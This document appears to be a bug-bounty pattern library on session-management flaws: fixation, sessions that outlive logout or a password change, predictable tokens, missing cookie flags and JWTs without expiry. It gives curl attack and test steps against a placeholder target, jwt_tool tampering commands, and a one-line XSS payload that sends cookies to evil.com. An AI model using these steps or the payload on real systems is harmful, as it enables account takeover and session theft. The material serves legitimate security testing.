# Disclosed Reports — Session Management

Pattern library built from public bug bounty reports. The **2 cited below** are clickable and content-verified; the rest of the patterns are operator knowledge from public disclosures. This skill's `report_count` was previously asserted without a backing corpus and is now reconciled to what is actually cited (2), per the convention in this directory's README. Session-handling bugs are usually disclosed inside a broader finding (a fixation riding on an XSS, a logout flaw inside an account-takeover chain), so standalone citable reports are rare and the count is deliberately small.

---

## Cited Public Examples

### Session identifier not rotated at login, and not destroyed at logout
- **Source:** Session fixation across several add-on applications built on the same platform, where the session ID survived authentication (<https://hackerone.com/reports/423136>, H1-514); and a marketplace where logging out cleared the cookie client-side but left the server-side session alive, so an old cookie still authenticated (<https://hackerone.com/reports/1162443>, $500).
- **Pattern shape:** The session ID is issued before authentication and never rotated when privileges change, or logout only deletes the client cookie while the server keeps the session record valid until it expires. Both are invisible to a functional test and obvious to a replay.
- **Key trick:** Capture the pre-login cookie, authenticate, and replay the old value; then log out and replay the post-logout cookie against an authenticated endpoint. On estates with several apps on one cookie domain, replay across apps — that is where the fixation window is widest.
- **Why it matters:** On a shared or compromised machine it converts a one-time cookie theft into durable access, and it is the standard tail of an XSS finding.


## Pattern 1: Session Fixation → Admin Takeover (Critical, $7,500)

**Endpoint:** Login form — server accepts `PHPSESSID` cookie pre-auth and does NOT regenerate on login.

**Attack:**
```bash
# Step 1: Set attacker-controlled session ID (pre-auth request)
curl -s -c - https://target.com/login \
  -H "Cookie: PHPSESSID=attacker-controlled-12345" > /dev/null

# Step 2: Social engineer admin to open:
# https://target.com/login?PHPSESSID=attacker-controlled-12345

# Step 3: After admin logs in with attacker's session ID, use it:
curl -s https://target.com/admin \
  -H "Cookie: PHPSESSID=attacker-controlled-12345"
# Returns admin panel content
```

**Root cause:** PHP `session_start()` without `session_regenerate_id(true)` on successful authentication.

**Impact:** ATO for any user who opens the crafted login link.

---

## Pattern 2: Session Not Invalidated After Logout (High, $3,000)

**Test:**
```bash
# 1. Login
SESSION=$(curl -s -c - -X POST https://target.com/api/login \
  -d '{"email":"test@test.com","password":"pass"}' | \
  grep -i "session" | awk '{print $7}')

# 2. Logout
curl -s -X POST https://target.com/api/logout \
  -H "Cookie: session=$SESSION"

# 3. Use old session
STATUS=$(curl -s -o /dev/null -w "%{http_code}" \
  https://target.com/api/me -H "Cookie: session=$SESSION")
echo "Post-logout status: $STATUS"
# Expected: 401. Got: 200 → VULNERABLE
```

**Root cause:** Server-side session store not cleared on logout; only client-side cookie deleted.

---

## Pattern 3: Session Survives Password Change (High, $4,000)

**Scenario:** Attacker has stolen session (via XSS, network sniff, or MITM). Victim changes password. Old session should be invalidated.

**Test:** Use two browsers simultaneously. Session from browser A should be invalidated when browser B changes password.

**Impact:** Persistent ATO — changing password doesn't help the victim.

---

## Pattern 4: Predictable Sequential Session Token (High, $5,000)

**Tokens observed:**
```
Session 1: a1b2c3d400000001
Session 2: a1b2c3d400000002
Session 3: a1b2c3d400000003
```

**Attack:** Register, get session token, increment last 8 hex digits → enumerate other users' sessions.

**Impact:** Any user's session can be guessed with ~10,000 attempts.

---

## Pattern 5: Missing HttpOnly → XSS Cookie Theft (Medium, $1,500)

**Set-Cookie header:**
```
Set-Cookie: session=TOKEN123; Path=/; SameSite=Lax
```

**Missing:** `HttpOnly` flag

**XSS payload:**
```javascript
fetch('https://evil.com/steal?c=' + encodeURIComponent(document.cookie));
```

**Note:** This is a chained finding — report as part of the XSS finding, not standalone.

---

## Pattern 6: JWT Without Expiry → Permanent Session (High, $2,500)

**Decoded JWT payload:**
```json
{
  "userId": 12345,
  "role": "admin",
  "iat": 1640000000
}
```

**Missing:** `exp` (expiration) claim.

**Impact:** Stolen JWT gives permanent access. No way to revoke on logout.

**Test:**
```bash
# Login, capture JWT
JWT="eyJ..."

# Logout (client-side only)
# Wait 24 hours, then:
curl -s https://target.com/api/me -H "Authorization: Bearer $JWT"
# If returns 200 → no expiry
```

---

## Pattern 7: Session Cookie Over HTTP (Low, $300)

**Set-Cookie:**
```
Set-Cookie: auth=TOKEN; Path=/; HttpOnly; SameSite=Lax
```

**Missing:** `Secure` flag

**Impact:** Cookie transmitted over HTTP if mixed-content page or HTTP-accessible subdomain exists.

---

## Tool Reference

```bash
# JWT analysis
jwt_tool TOKEN -T   # tamper mode (alg:none, HS256 brute)
jwt_tool TOKEN -d   # decode and display all claims

# Session entropy analysis
for i in $(seq 1 10); do
  curl -sI https://target.com/ | grep -i "set-cookie" | grep -oP 'session=\K[^;]+'
done

# Cookie attribute check
curl -sI https://target.com/ | grep -i "set-cookie"
# Verify: HttpOnly, Secure, SameSite=Strict/Lax present
```
